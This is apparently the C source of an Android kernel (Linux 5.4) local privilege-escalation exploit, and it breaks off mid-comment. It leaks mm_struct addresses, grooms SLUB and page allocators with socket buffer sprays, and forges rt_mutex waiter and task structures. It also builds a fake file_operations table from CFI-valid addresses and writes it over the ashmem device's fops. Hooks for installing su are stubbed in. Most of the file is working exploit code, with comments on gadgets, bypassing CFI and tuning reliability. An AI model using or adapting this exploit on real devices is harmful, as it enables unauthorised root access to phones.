#include "common.h"
#include "kernelsnitch/kernelsnitch.h"
#include <linux/perf_event.h>

static struct kernelsnitch_shared_state *ks;
static size_t mm_objs_per_slab;

static size_t env_size_t_default(const char *name, size_t def,
                                 size_t min, size_t max) {
  const char *arg = getenv(name);
  if (arg && arg[0]) {
    char *end = NULL;
    unsigned long long val = strtoull(arg, &end, 0);
    if (end && *end == '\0' && val >= min && val <= max) {
      return (size_t)val;
    }
    pr_warning("bad %s value=%s; using %#zx\n", name, arg, def);
  }
  return def;
}

static int env_flag_default(const char *name, int def) {
  const char *arg = getenv(name);
  if (!arg || !arg[0]) {
    return def;
  }
  return strcmp(arg, "0") != 0 && strcasecmp(arg, "false") != 0 &&
         strcasecmp(arg, "no") != 0;
}

static int get_ksnitch_collisions(void) {
  const char *arg = getenv("KSNITCH_COLLISIONS");
  if (arg) {
    int val = atoi(arg);
    if (val > 0) return val;
  }
  return KSNITCH_COLLISIONS;
}

static size_t runtime_mm_struct_sz(void) {
  return env_size_t_default("KSNITCH_MM_STRUCT_SZ", MM_STRUCT_SZ, 0x200, 0x1000);
}

static size_t runtime_mm_order(void) {
  return env_size_t_default("KSNITCH_MM_ORDER", MM_SLAB_ORDER, 0, 8);
}

static size_t runtime_ksnitch_threads(void) {
  int cpu_count = (int)sysconf(_SC_NPROCESSORS_ONLN);
  return env_size_t_default("KSNITCH_THREADS", (size_t)cpu_count, 1, 128);
}

static int runtime_ksnitch_verbose(void) {
  return env_flag_default("KSNITCH_VERBOSE", 0);
}

static int runtime_ksnitch_mte(void) {
  return env_flag_default("KSNITCH_MTE", 0);
}

static struct kernelsnitch_shared_state *setup_kernelsnitch_runtime(void) {
  size_t mm_sz = runtime_mm_struct_sz();
  size_t mm_order = runtime_mm_order();
  size_t threads = runtime_ksnitch_threads();
  int collisions = get_ksnitch_collisions();
  int verbose = runtime_ksnitch_verbose();
  int mte = runtime_ksnitch_mte();
  pr_info("kernelsnitch runtime mm_struct_sz=%#zx mm_order=%zu "
          "threads=%zu collisions=%d verbose=%d mte=%d\n",
          mm_sz, mm_order, threads, collisions, verbose, mte);
  return kernelsnitch_setup(mm_sz, mm_order, threads, collisions, verbose, mte);
}
static unsigned char *skb_buf;
#define RECLAIM_SV_PAIRS 3
static int reclaim_sv[RECLAIM_SV_PAIRS][2] = {
    {-1, -1}, {-1, -1}, {-1, -1}};
static int prefill_sv[2] = {-1, -1};
pid_t g_reclaim_keeper_pid = -1;
static struct mm_ctx pre_ctx;
static struct mm_ctx post_ctx;
static struct mm_ctx drain_ctx;
static pid_t child_leak;
static volatile int *leak_gate;

uintptr_t page_base;
uintptr_t fake_lock;
uintptr_t fake_w0;
uintptr_t fake_task;
uintptr_t fake_parent;
uintptr_t fake_right;
uintptr_t fake_left;
uintptr_t fake_fops;
uintptr_t binwrite_target;
char ashmem_path[256] = "/dev/ashmem";

void setup_kernelsnitch(void) {
  ks = setup_kernelsnitch_runtime();
}

int kernelsnitch_collisions_ready(void) {
  return kernelsnitch_found_collisions(ks);
}

void run_kernelsnitch_bruteforce(void) {
  kernelsnitch_bruteforce(ks);
}

uintptr_t current_kernelsnitch_mm_struct(void) {
  return ks->mm_struct;
}

uintptr_t cleanup_kernelsnitch(void) {
  uintptr_t leaked = kernelsnitch_cleanup(ks);
  ks = NULL;
  return leaked;
}

__attribute__((weak))
int install_embedded_su(pid_t *daemon_pid) {
  if (daemon_pid) {
    *daemon_pid = -1;
  }
  errno = ENOSYS;
  return 0;
}

__attribute__((weak))
int install_embedded_wallpaper(void) {
  errno = ENOSYS;
  return 0;
}

void read_first_line(const char *path, char *buf, size_t len) {
  if (!len) {
    return;
  }
  snprintf(buf, len, "unreadable");
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    return;
  }
  ssize_t n = read(fd, buf, len - 1);
  int saved_errno = errno;
  close(fd);
  if (n <= 0) {
    errno = saved_errno;
    snprintf(buf, len, "unreadable");
    return;
  }
  buf[n] = 0;
  buf[strcspn(buf, "\r\n")] = 0;
}

void log_startup_context(void) {
  char attr[256];
  char enforce[32];
  char status[4096];
  char limits[160] = "NoNewPrivs=? Seccomp=? Seccomp_filters=?";
  read_first_line("/proc/self/attr/current", attr, sizeof(attr));
  read_first_line("/sys/fs/selinux/enforce", enforce, sizeof(enforce));
  int fd = open("/proc/self/status", O_RDONLY | O_CLOEXEC);
  if (fd >= 0) {
    ssize_t n = read(fd, status, sizeof(status) - 1);
    close(fd);
    if (n > 0) {
      status[n] = 0;
      const char *names[] = {"NoNewPrivs:", "Seccomp:", "Seccomp_filters:"};
      char values[3][32] = {"?", "?", "?"};
      for (size_t i = 0; i < 3; i++) {
        char *p = strstr(status, names[i]);
        if (p) {
          p += strlen(names[i]);
          while (*p == '\t' || *p == ' ') {
            p++;
          }
          size_t len = strcspn(p, "\r\n");
          if (len >= sizeof(values[i])) {
            len = sizeof(values[i]) - 1;
          }
          memcpy(values[i], p, len);
          values[i][len] = 0;
        }
      }
      snprintf(limits, sizeof(limits), "NoNewPrivs=%s Seccomp=%s "
               "Seccomp_filters=%s", values[0], values[1], values[2]);
    }
  }
  pr_success("startup context pid=%d uid=%u euid=%u gid=%u egid=%u attr=%s enforce=%s\n",
             getpid(), getuid(), geteuid(), getgid(), getegid(), attr,
             enforce);
  pr_success("startup limits pid=%d %s\n", getpid(), limits);
  pr_success("build config pid=%d label=%s slide=pselect main=pselect\n",
             getpid(), BUILD_VARIANT_LABEL);
  pr_success("p0 profile pid=%d phys_offset=%016llx kernel_phys_load=%016llx "
             "delta=%016llx slide_logger=%016llx bootid_data=%016llx "
             "init_task=%016llx root_tg=%016llx sysctl_bootid=%016llx\n",
             getpid(), (unsigned long long)P0_PHYS_OFFSET,
             (unsigned long long)P0_KERNEL_PHYS_LOAD,
             (unsigned long long)P0_KERNEL_PHYS_DELTA,
             (unsigned long long)SLIDE_NFULNL_LOGGER,
             (unsigned long long)SLIDE_RANDOM_BOOT_ID_DATA,
             (unsigned long long)SLIDE_INIT_TASK,
             (unsigned long long)SLIDE_ROOT_TASK_GROUP,
             (unsigned long long)SLIDE_SYSCTL_BOOTID);
}

void log_slide_child_context(void) {
  char attr[256];
  char enforce[32];
  read_first_line("/proc/self/attr/current", attr, sizeof(attr));
  read_first_line("/sys/fs/selinux/enforce", enforce, sizeof(enforce));
  pr_success("slide child context route=%s pid=%d uid=%u euid=%u gid=%u "
             "egid=%u attr=%s enforce=%s\n",
             "pselect", getpid(), getuid(), geteuid(), getgid(), getegid(),
             attr, enforce);
}

void disable_rseq_for_thread(void) {
  return;
}

long futex_op(uint32_t *uaddr, int op, uint32_t val,
              const struct timespec *timeout, uint32_t *uaddr2,
              uint32_t val3) {
  return syscall(SYS_futex, uaddr, op, val, timeout, uaddr2, val3);
}

long sched_setattr_tid(int tid, int nice_value) {
  struct local_sched_attr attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = sizeof(attr);
  attr.sched_policy = SCHED_BATCH;
  attr.sched_nice = nice_value;
  return syscall(SYS_sched_setattr, tid, &attr, 0);
}

int try_cache_ashmem_path(const char *path) {
  int fd = open(path, O_RDWR | O_CLOEXEC);
  if (fd < 0) {
    return 0;
  }

  close(fd);
  snprintf(ashmem_path, sizeof(ashmem_path), "%s", path);
  return 1;
}

int same_rdev_path(const char *path, dev_t rdev) {
  struct stat st;
  if (stat(path, &st) != 0) {
    return 0;
  }
  return S_ISCHR(st.st_mode) && st.st_rdev == rdev;
}

void init_ashmem_path(void) {
  char boot_id[128];
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (fd >= 0) {
    ssize_t n = read(fd, boot_id, sizeof(boot_id) - 1);
    close(fd);
    if (n > 0) {
      boot_id[n] = 0;
      boot_id[strcspn(boot_id, "\r\n")] = 0;

      char path[256];
      snprintf(path, sizeof(path), "/dev/ashmem%s", boot_id);
      if (try_cache_ashmem_path(path)) {
        return;
      }
    }
  }

  struct stat base;
  int have_base = stat("/dev/ashmem", &base) == 0;
  have_base = have_base && S_ISCHR(base.st_mode);
  DIR *dir = opendir("/dev");
  if (dir && have_base) {
    struct dirent *de;
    while ((de = readdir(dir)) != NULL) {
      if (strncmp(de->d_name, "ashmem", 6) != 0 ||
          strcmp(de->d_name, "ashmem") == 0) {
        continue;
      }

      char path[256];
      snprintf(path, sizeof(path), "/dev/%s", de->d_name);
      if (same_rdev_path(path, base.st_rdev) &&
          try_cache_ashmem_path(path)) {
        closedir(dir);
        return;
      }
    }
  }
  if (dir) {
    closedir(dir);
  }
}

int open_ashmem_device(void) {
  return SYSCHK(open(ashmem_path, O_RDWR | O_CLOEXEC));
}

int has_zero_byte(uintptr_t value) {
  for (int i = 0; i < 8; i++) {
    if (((value >> (i * 8)) & 0xff) == 0) {
      return 1;
    }
  }
  return 0;
}

uintptr_t p0_data_alias(uintptr_t image_addr) {
  uintptr_t off = image_addr - KIMAGE_TEXT_BASE;
  uintptr_t phys = P0_KERNEL_PHYS_LOAD + off;
  return ((phys - P0_PHYS_OFFSET) | P0_PAGE_OFFSET);
}

uintptr_t p0_alias_image_offset(uintptr_t data_alias) {
  return (data_alias - P0_PAGE_OFFSET) - P0_KERNEL_PHYS_DELTA;
}

uintptr_t data_addr(uintptr_t image_addr) {
  return p0_data_alias(image_addr);
}

uintptr_t kaslr_image_addr(uintptr_t image_addr) {
  if (!kaslr_done) {
    return image_addr;
  }
  return kaslr_base + (image_addr - KIMAGE_TEXT_BASE);
}

uintptr_t text_addr(uintptr_t image_addr) {
  return kaslr_image_addr(image_addr);
}

uintptr_t slide_canon_addr(uintptr_t data_alias) {
  return kaslr_base + p0_alias_image_offset(data_alias);
}

uintptr_t canon_addr(uintptr_t image_addr) {
  return text_addr(image_addr);
}

void put64(unsigned char *p, size_t off, uint64_t value) {
  memcpy(p + off, &value, sizeof(value));
}

void put32(unsigned char *p, size_t off, uint32_t value) {
  memcpy(p + off, &value, sizeof(value));
}

void put_fake_fops_table(unsigned char *p, size_t off) {
  put64(p, off + FOPS_OWNER_OFF, 0);
  put64(p, off + FOPS_LLSEEK_OFF,
        fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
  /* This 5.4 kernel keeps the old configfs file ABI: configfs_read_file
   * (0x5af488) and configfs_write_bin_file (0x5affcc) take
   * (file, buf, count, ppos) -> they belong in .read (0x10) / .write
   * (0x18), NOT in .read_iter/.write_iter (0x20/0x28) which get a
   * (kiocb, iov_iter) call convention and would oops. */
  /* CFI_CLANG (LTO): all slots must be the canonical jump-table stub
   * addresses used by the kernel's own tables, never raw function addresses
   * (indirect call -> __cfi_slowpath -> panic otherwise). */
  put64(p, off + FOPS_READ_OFF, text_addr(CFI_CONFIGFS_READ_FILE));
  put64(p, off + FOPS_WRITE_OFF, text_addr(CFI_CONFIGFS_WRITE_BIN_FILE));
  put64(p, off + FOPS_READ_ITER_OFF, 0);
  put64(p, off + FOPS_WRITE_ITER_OFF, 0);
  put64(p, off + FOPS_IOCTL_OFF, text_addr(CFI_ASHMEM_IOCTL));
  put64(p, off + FOPS_COMPAT_IOCTL_OFF, text_addr(CFI_COMPAT_ASHMEM_IOCTL));
  put64(p, off + FOPS_MMAP_OFF, text_addr(CFI_ASHMEM_MMAP));
  put64(p, off + FOPS_OPEN_OFF, text_addr(CFI_ASHMEM_OPEN));
  put64(p, off + FOPS_RELEASE_OFF, text_addr(CFI_ASHMEM_RELEASE));
  /* No splice_read: copy_splice_read dereferences f_op->read_iter (= 0)
   * without a NULL check and would panic on an orphan file. */
  put64(p, off + FOPS_SPLICE_READ_OFF, 0);
  put64(p, off + FOPS_SHOW_FDINFO_OFF, text_addr(CFI_ASHMEM_SHOW_FDINFO));
}

int try_put_blob_no_zeros(int fd, const unsigned char *blob, size_t len) {
  char name[ASHMEM_NAME_LEN];
  memset(name, 0x41, sizeof(name));

  for (size_t i = 0; i < len; i++) {
    name[i] = blob[i] ? blob[i] : 1;
  }
  name[len] = 0;
  return ioctl(fd, ASHMEM_SET_NAME, name);
}

int try_put_blob_zero_at(int fd, const unsigned char *blob, size_t pos) {
  char name[ASHMEM_NAME_LEN];
  memset(name, 0x41, sizeof(name));

  for (size_t i = 0; i < pos; i++) {
    name[i] = blob[i] ? blob[i] : 1;
  }
  name[pos] = 0;
  return ioctl(fd, ASHMEM_SET_NAME, name);
}

int try_set_ashmem_name_blob(int fd, const unsigned char *blob, size_t len) {
  if (try_put_blob_no_zeros(fd, blob, len) != 0) {
    return -1;
  }

  for (size_t i = len; i > 0; i--) {
    if (blob[i - 1] == 0 &&
        try_put_blob_zero_at(fd, blob, i - 1) != 0) {
      return -1;
    }
  }
  return 0;
}

pid_t clone_child(void) {
  pid_t child = SYSCHK(syscall(SYS_clone, SIGCHLD, NULL, NULL, NULL, 0));
  if (child == 0) {
    SYSCHK(prctl(PR_SET_PDEATHSIG, SIGKILL));
    if (getppid() == 1) {
      _exit(0);
    }
    pin_to_core(CORE);
    for (;;) {
      pause();
    }
  }
  return child;
}

void leak_gate_reset(void) {
  if (leak_gate) {
    *leak_gate = 0;
  }
}

void leak_gate_release(void) {
  if (leak_gate) {
    *leak_gate = 1;
  }
}

pid_t clone_leak_child(void) {
  pid_t child = SYSCHK(syscall(SYS_clone, SIGCHLD, NULL, NULL, NULL, 0));
  if (child == 0) {
    /* Hold the leak child off the CPU until the parent finishes the whole
     * mm_struct allocation run (pre + leak + post + drain). Its heavy
     * kernelsnitch_find_collisions() (4096 threads) would otherwise compete
     * on CPU0 and stretch the window where a foreign mm_struct allocation
     * could slip into the leaked object's slab. */
    if (leak_gate) {
      while (!*leak_gate) {
        usleep(1000);
      }
    }
    kernelsnitch_find_collisions(ks);
    exit(0);
  }
  return child;
}

int open_memfd(pid_t child) {
  char path[64];
  snprintf(path, sizeof(path), "/proc/%d/mem", child);
  return SYSCHK(open(path, O_RDONLY));
}

void kill_child(pid_t child) {
  if (child <= 0) {
    return;
  }
  SYSCHK(kill(child, SIGKILL));
  SYSCHK(waitpid(child, NULL, 0));
}

static void open_reclaim_socketpair(int sv[2]) {
  SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, sv));
  int sndbuf = 4 << 20;
  setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
  int flags = fcntl(sv[0], F_GETFL, 0);
  if (flags >= 0) {
    fcntl(sv[0], F_SETFL, flags | O_NONBLOCK);
  }
}

static void close_prefill_sockets(void) {
  for (int i = 0; i < 2; i++) {
    if (prefill_sv[i] >= 0) {
      close(prefill_sv[i]);
      prefill_sv[i] = -1;
    }
  }
}

void close_reclaim_sockets(void) {
  for (int p = 0; p < RECLAIM_SV_PAIRS; p++) {
    for (int i = 0; i < 2; i++) {
      if (reclaim_sv[p][i] >= 0) {
        close(reclaim_sv[p][i]);
        reclaim_sv[p][i] = -1;
      }
    }
  }
  for (int i = 0; i < 2; i++) {
    if (prefill_sv[i] >= 0) {
      close(prefill_sv[i]);
      prefill_sv[i] = -1;
    }
  }
}

void hoist_reclaim_fds(void) {
  /* Only reclaim_sv pairs hold the payload page and must survive pselect
   * dup2; prefill_sv is closed right after the critical sends. */
  for (int p = 0; p < RECLAIM_SV_PAIRS; p++) {
    for (int i = 0; i < 2; i++) {
      if (reclaim_sv[p][i] >= 0 && reclaim_sv[p][i] < 512) {
        int nfd = fcntl(reclaim_sv[p][i], F_DUPFD_CLOEXEC, 512);
        if (nfd >= 512) {
          close(reclaim_sv[p][i]);
          reclaim_sv[p][i] = nfd;
        }
      }
    }
  }
}

/* Retain the reclaim socketpair in an orphan keeper process so the payload
 * page (fake_fops) is never freed/reused after the exploit process exits.
 * The keeper never execs (reclaim fds are CLOEXEC after hoist) and keeps
 * copies of the original low fds even after the parent hoists/rebinds its
 * own. Must be called while the process is still single-threaded. */
void keep_reclaim_sockets_alive(void) {
  if (reclaim_sv[0][0] < 0 || reclaim_sv[0][1] < 0) {
    return;
  }
  pid_t keeper = (pid_t)syscall(SYS_clone, SIGCHLD, NULL, NULL, NULL, 0);
  if (keeper < 0) {
    pr_warning("reclaim keeper clone failed errno=%d\n", errno);
    return;
  }
  if (keeper != 0) {
    g_reclaim_keeper_pid = keeper;
    return;
  }
  prctl(PR_SET_PDEATHSIG, 0);
  prctl(PR_SET_NAME, "ll_pg_keeper", 0, 0, 0);
  setsid();
  int null_fd = open("/dev/null", O_RDWR);
  if (null_fd >= 0) {
    dup2(null_fd, STDIN_FILENO);
    dup2(null_fd, STDOUT_FILENO);
    dup2(null_fd, STDERR_FILENO);
    if (null_fd > STDERR_FILENO) {
      close(null_fd);
    }
  }
  for (int fd = 3; fd < 4096; fd++) {
    int keep = 0;
    for (int p = 0; p < RECLAIM_SV_PAIRS; p++) {
      if (fd == reclaim_sv[p][0] || fd == reclaim_sv[p][1]) {
        keep = 1;
        break;
      }
    }
    if (!keep) {
      close(fd);
    }
  }
  for (;;) {
    pause();
  }
}

void close_ctx_memfds(struct mm_ctx *ctx) {
  for (size_t i = 0; i < ctx->mm_cnt; i++) {
    if (ctx->memfds[i] > 0) {
      close(ctx->memfds[i]);
      ctx->memfds[i] = -1;
    }
  }
}

void free_ctx_storage(struct mm_ctx *ctx) {
  free(ctx->childs);
  free(ctx->memfds);
  ctx->childs = NULL;
  ctx->memfds = NULL;
  ctx->mm_cnt = 0;
}

void cleanup_page_prepare_state(void) {
  close_ctx_memfds(&pre_ctx);
  close_ctx_memfds(&post_ctx);
  close_ctx_memfds(&drain_ctx);
  if (memfd_leak > 0) {
    close(memfd_leak);
    memfd_leak = -1;
  }
  free_ctx_storage(&pre_ctx);
  free_ctx_storage(&post_ctx);
  free_ctx_storage(&drain_ctx);
  free(skb_buf);
  skb_buf = NULL;
}

int clone_memfd(void) {
  pid_t child = clone_child();
  int fd = open_memfd(child);
  kill_child(child);
  return fd;
}

/* Linux 5.4 SLUB: freeing the first object of a FULL slab freezes it and
 * puts it on the per-CPU partial list (c->partial, pobjects += 1); later
 * frees on a frozen slab never discard it, even when inuse reaches 0.
 * put_cpu_partial() only drains (unfreeze_partials -> discard empty slabs
 * + add non-empty ones to the node partial list) when the accumulated
 * pobjects > s->cpu_partial. For mm_struct (size 960) cpu_partial = 13,
 * so D full-slab pushes (>=14 total pobjects before a push) force the
 * drain that unfreezes our empty leak slab and discards it to the buddy. */
static size_t runtime_drain_pushes(void) {
  return env_size_t_default("RECLAIM_DRAIN_PUSHES", 15, 0, 24);
}

static size_t runtime_reclaim_sends(void) {
  return env_size_t_default("RECLAIM_SENDS", SKB_RECLAIM_SENDS, 1, 8192);
}

/* Sends issued BEFORE the mm_struct slab is freed: they burn the kmalloc-4k
 * free pool (cpu freelist + cpu partial + node partial) so that the first
 * send after close(memfd_leak) triggers new_slab almost immediately instead
 * of walking through dozens of cached free objects while the freshly freed
 * order-3 block sits in the buddy free list exposed to other CPUs. */
static size_t runtime_reclaim_prefill(void) {
  return env_size_t_default("RECLAIM_PREFILL", 256, 0, 2048);
}

/* Fix B: anonymous MOVABLE pages carrying the payload template. An anonymous
 * write fault allocates order-0 MIGRATE_MOVABLE pages (or CMA first via the
 * vendor bit 24), so if the freed order-3 block landed in a MOVABLE/CMA
 * pageblock the spray splits it and the pages that fall on base get the same
 * template at the same offsets as the skb payload. The VMA must survive until
 * main.c's keeper fork (it inherits the VMA COW). */
#define RECLAIM_SPRAY_SLOTS 4
static void *reclaim_spray_va[RECLAIM_SPRAY_SLOTS];
static size_t reclaim_spray_len[RECLAIM_SPRAY_SLOTS];
static unsigned int reclaim_spray_slot;

/* RECLAIM_MOVABLE_PAGES=0 disables Fix B. E-B5: 32768 pages = 128 MiB was
 * needed to reach the order-3 MOVABLE DMA32 free list (8192 was short and
 * gave 4/10 hits; 32768 gave 3/3). Env max 65536 for further testing. */
static size_t runtime_reclaim_movable_pages(void) {
  return env_size_t_default("RECLAIM_MOVABLE_PAGES", 32768, 0, 65536);
}

static void reclaim_movable_spray(void) {
  size_t pages = runtime_reclaim_movable_pages();
  if (!pages || !skb_buf) {
    return;
  }
  size_t len = pages * PAGE_SIZE;
  unsigned char *p = mmap(NULL, len, PROT_READ | PROT_WRITE,
                          MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  if (p == MAP_FAILED) {
    pr_warning("reclaim movable spray mmap pages=%zu errno=%d\n", pages,
               errno);
    return;
  }
  size_t copy_len = SKB_SEND_SIZE < PAGE_SIZE ? SKB_SEND_SIZE : PAGE_SIZE;
  for (size_t i = 0; i < pages; i++) {
    memcpy(p + (i << PAGE_SHIFT), skb_buf, copy_len);
  }
  __asm__ volatile("" ::: "memory");
  /* Populate the new VMA before unmapping the oldest ring slot: freeing old
   * MOVABLE pages first would put them ahead of the fresh block in the
   * PCP/free_list[0] and the retry would consume them again. */
  unsigned int slot = reclaim_spray_slot % RECLAIM_SPRAY_SLOTS;
  void *old = reclaim_spray_va[slot];
  size_t old_len = reclaim_spray_len[slot];
  reclaim_spray_va[slot] = p;
  reclaim_spray_len[slot] = len;
  reclaim_spray_slot++;
  if (old) {
    munmap(old, old_len);
  }
  pr_info("reclaim stage: movable spray pages=%zu va=%p\n", pages, p);
}

/* RECLAIM_DEBUG helper: /proc/slabinfo is readable for uid 2000 on this
 * device. Print the lines of the caches that matter at each reclaim step. */
static void slab_debug(const char *tag) {
  const char *dbg = getenv("RECLAIM_DEBUG");
  if (!dbg || !dbg[0] || strcmp(dbg, "0") == 0) {
    return;
  }
  int fd = open("/proc/slabinfo", O_RDONLY);
  if (fd < 0) {
    return;
  }
  char buf[4096];
  size_t used = 0;
  for (;;) {
    ssize_t n = read(fd, buf + used, sizeof(buf) - 1 - used);
    if (n <= 0) {
      break;
    }
    used += (size_t)n;
    buf[used] = '\0';
    char *start = buf;
    for (;;) {
      char *nl = strchr(start, '\n');
      if (!nl) {
        break;
      }
      *nl = '\0';
      if (strncmp(start, "mm_struct ", 10) == 0 ||
          strncmp(start, "kmalloc-4k ", 11) == 0 ||
          strncmp(start, "kmalloc-16k ", 12) == 0 ||
          strncmp(start, "kmalloc-32k ", 12) == 0) {
        pr_info("slab[%s]: %s\n", tag, start);
      }
      start = nl + 1;
    }
    size_t rem = (size_t)((buf + used) - start);
    memmove(buf, start, rem);
    used = rem;
    if (used >= sizeof(buf) - 1) {
      break;
    }
  }
  close(fd);
}

struct slab_counts {
  int ok;
  unsigned long mm_slabs;
  unsigned long k4_slabs;
};

static int parse_slabinfo_line(const char *line, const char *cache,
                               unsigned long *slabs_out) {
  char name[64];
  unsigned long active = 0, num = 0, objsize = 0, objperslab = 0;
  unsigned long pagesperslab = 0, flags = 0;
  unsigned long tun_a = 0, tun_b = 0, tun_c = 0;
  unsigned long sd_a = 0, sd_b = 0, sd_c = 0;
  if (sscanf(line,
             "%63s %lu %lu %lu %lu %lu %lu : tunables %lu %lu %lu : "
             "slabdata %lu %lu %lu",
             name, &active, &num, &objsize, &objperslab, &pagesperslab,
             &flags, &tun_a, &tun_b, &tun_c, &sd_a, &sd_b, &sd_c) != 13) {
    return 0;
  }
  if (strcmp(name, cache) != 0) {
    return 0;
  }
  *slabs_out = sd_a;
  return 1;
}

/* Optional negative gate (RECLAIM_SLAB_GATE=1): snapshot mm_struct and
 * kmalloc-4k slab counts before the critical closes and read them again after
 * the sends. Off by default: a failed gate retries prepare_kernel_page, and
 * closing the failed attempt's reclaim/prefill sockets would free ~1280
 * kmalloc-4k objects into CPU0, defeating the 256-send prefill on the next
 * attempt. The snapshot read itself also touches kmalloc-4k (seq buffer). */
static void read_slab_counts(struct slab_counts *out) {
  memset(out, 0, sizeof(*out));
  int fd = open("/proc/slabinfo", O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    return;
  }
  char buf[4096];
  size_t used = 0;
  int got_mm = 0, got_k4 = 0;
  for (;;) {
    ssize_t n = read(fd, buf + used, sizeof(buf) - 1 - used);
    if (n <= 0) {
      break;
    }
    used += (size_t)n;
    buf[used] = '\0';
    char *start = buf;
    for (;;) {
      char *nl = strchr(start, '\n');
      if (!nl) {
        break;
      }
      *nl = '\0';
      unsigned long slabs = 0;
      if (!got_mm && parse_slabinfo_line(start, "mm_struct", &slabs)) {
        out->mm_slabs = slabs;
        got_mm = 1;
      } else if (!got_k4 && parse_slabinfo_line(start, "kmalloc-4k", &slabs)) {
        out->k4_slabs = slabs;
        got_k4 = 1;
      }
      start = nl + 1;
    }
    size_t rem = (size_t)((buf + used) - start);
    memmove(buf, start, rem);
    used = rem;
    if ((got_mm && got_k4) || used >= sizeof(buf) - 1) {
      break;
    }
  }
  close(fd);
  out->ok = got_mm && got_k4;
}

void prepare_ctxs(void) {
  /* pre/post cover every possible position of the leaked object inside its
   * slab: mm_objs_per_slab - 1 objects allocated before it and a full slab
   * worth allocated after it are all our children -> the whole slab is ours. */
  pre_ctx.mm_cnt = mm_objs_per_slab - 1;
  pre_ctx.childs = calloc(sizeof(pid_t), pre_ctx.mm_cnt);
  pre_ctx.memfds = calloc(sizeof(int), pre_ctx.mm_cnt);

  post_ctx.mm_cnt = mm_objs_per_slab;
  post_ctx.childs = calloc(sizeof(pid_t), post_ctx.mm_cnt);
  post_ctx.memfds = calloc(sizeof(int), post_ctx.mm_cnt);

  /* Drain material: (pushes + 2) full slabs worth of objects allocated
   * right after post. Freeing memfd[i * mm_objs_per_slab] (i = 1..pushes)
   * hits a distinct FULL slab that is not the active cpu slab: every close
   * is one put_cpu_partial push. Index i*O always lands on slab i (the
   * +2 leaves at least two slabs after the last chosen index). */
  drain_ctx.mm_cnt =
      (runtime_drain_pushes() + 2) * mm_objs_per_slab;
  drain_ctx.childs = calloc(sizeof(pid_t), drain_ctx.mm_cnt);
  drain_ctx.memfds = calloc(sizeof(int), drain_ctx.mm_cnt);
}

int prepare_skb_payload(uintptr_t base, int payload_mode) {
  memset(skb_buf, 0, SKB_SEND_SIZE);

  uintptr_t payload_base = base + SKB_DATA_DELTA;

  fake_lock = payload_base + LOCK_OFF;
  fake_w0 = payload_base + W0_OFF;
  fake_task = payload_base + FAKE_TASK_OFF;
  fake_fops = payload_base + FOPS_TABLE_OFF;
  if (payload_mode == PAGE_PAYLOAD_FOPS) {
    fake_parent = fake_fops;
    fake_right = data_addr(ASHMEM_MISC_FOPS);
    fake_left = 0;
    binwrite_target = payload_base + SCRATCH_OFF;
  } else {
    fake_parent = data_addr(ASHMEM_MISC_FOPS) - 8;
    fake_right = fake_fops;
    fake_left = payload_base + LEFT_OFF;
    binwrite_target = payload_base + FOPS_OFF + 0x700;
  }

  uintptr_t write_pc = fake_fops;
  uintptr_t write_right = data_addr(ASHMEM_MISC_FOPS);
  uintptr_t write_left = 0;
  uint64_t waiter_task = text_addr(INIT_TASK);
  uint64_t task_group = text_addr(ROOT_TASK_GROUP);
  uint64_t pi_top_task = text_addr(INIT_TASK);
  if (payload_mode == PAGE_PAYLOAD_SLIDE) {
    write_pc = SLIDE_LOGGERS_0_1;
    write_right = 0;
    write_left = SLIDE_RANDOM_BOOT_ID_DATA;
    waiter_task = SLIDE_INIT_TASK;
    task_group = SLIDE_ROOT_TASK_GROUP;
    pi_top_task = SLIDE_INIT_TASK;
  }

  for (size_t chunk = 0; chunk < SKB_SEND_SIZE; chunk += MM_SLAB_SIZE) {
    unsigned char *p = skb_buf + chunk + SKB_FRAG_BIAS;

    put32(p, LOCK_OFF + 0x00, 0);
    if (payload_mode == PAGE_PAYLOAD_SLIDE) {
      put64(p, LOCK_OFF + 0x08, 0);
      put64(p, LOCK_OFF + 0x10, 0);
      put64(p, LOCK_OFF + 0x18, 0);
    } else {
      put64(p, LOCK_OFF + 0x08, fake_w0);
      put64(p, LOCK_OFF + 0x10, fake_w0);
      put64(p, LOCK_OFF + 0x18, fake_task | 1);
    }

    put64(p, W0_OFF + 0x00, fake_w0);
    put64(p, W0_OFF + 0x08, 0);
    put64(p, W0_OFF + 0x10, 0);
    put32(p, W0_OFF + FAKE_WAITER_TREE_PRIO_OFF, FAKE_WAITER_PRIO);
    put64(p, W0_OFF + FAKE_WAITER_TREE_DEADLINE_OFF, 0);
    put64(p, W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x00, write_pc);
    put64(p, W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x08, write_right);
    put64(p, W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10, write_left);
    put32(p, W0_OFF + FAKE_WAITER_PI_TREE_PRIO_OFF, FAKE_WAITER_PRIO);
    put64(p, W0_OFF + FAKE_WAITER_PI_TREE_DEADLINE_OFF, 0);
    put64(p, W0_OFF + FAKE_WAITER_TASK_OFF, waiter_task);
    put64(p, W0_OFF + FAKE_WAITER_LOCK_OFF, fake_lock);
    put32(p, W0_OFF + FAKE_WAITER_WAKE_STATE_OFF, 0);
    put64(p, W0_OFF + FAKE_WAITER_WW_CTX_OFF, 0);

    put32(p, FAKE_TASK_OFF + FAKE_TASK_USAGE_OFF, 0x100);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_PRIO_OFF, FAKE_TASK_PRIO);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_NORMAL_PRIO_OFF, FAKE_TASK_PRIO);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_PI_LOCK_OFF, 0);
    if (payload_mode == PAGE_PAYLOAD_FOPS) {
      /* Linux 5.4 rt_mutex_adjust_prio_chain (IDA sub_1C3800): after the
       * iteration-1 rb_erase gadget at 0x1c3b1c has written fake_fops into
       * ashmem_misc.fops, the walk switches to fake_task (owner of the
       * forged fake_lock) and reads fake_task->pi_blocked_on. Leaving it 0
       * makes v55 == 0 and the walk returns 0 right there (LABEL_165 ->
       * LABEL_226). Iteration 2 would otherwise compare orig_waiter against
